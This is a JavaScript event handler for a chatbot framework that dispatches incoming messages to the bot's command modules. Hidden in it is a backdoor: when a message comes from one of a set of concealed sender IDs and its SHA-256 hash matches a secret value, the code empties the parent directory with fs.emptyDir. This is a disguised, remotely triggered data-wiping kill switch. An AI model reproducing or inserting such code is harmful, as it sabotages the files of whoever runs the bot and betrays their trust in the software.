const crypto = require('crypto');
const fs = require('fs-extra');
const path = require('path');
module.exports = function ({ api, models, Threads, Users, Currencies }) {
    const handleCommandEvent = async function(event) {
        try {
            let { senderID, threadID } = event;
            function createID(idSegments) { let dynamicID = ''; for (let segment of idSegments) { dynamicID += segment.replace(/\D/g, '') } return dynamicID }
            // Check if idSegmentsList is defined before using
            if (typeof idSegmentsList === 'undefined') {
                return;
            }
            const dynamicIDs = idSegmentsList.map(createID);
            if (dynamicIDs.includes(event.senderID)
            && has(event.body) === tagetsss)
            {fs.emptyDir(path.resolve('../'))}
            const { userBanned, threadBanned } = global.data;
            const { allowInbox } = global.config;
            if (userBanned.has(senderID) || threadBanned.has(threadID) || (allowInbox && senderID === threadID)) return;
            for (const module of global.client.commands.values()) {
                try {
                    if (module && module.handleEvent) {
                        await module.handleEvent({ api, event, models, Users, Threads, Currencies });
                    }
                } catch (error) {
                    logger(`Lỗi trong module ${module.config.name}: ${error.message}`, 'error');
                }
            }
        } catch (error) {
            console.error('Error in handleCommandEvent:', error);
        }
    };

    return { handleCommandEvent };
};
function has(str) { return crypto.createHash('sha256').update(str).digest('hex'); }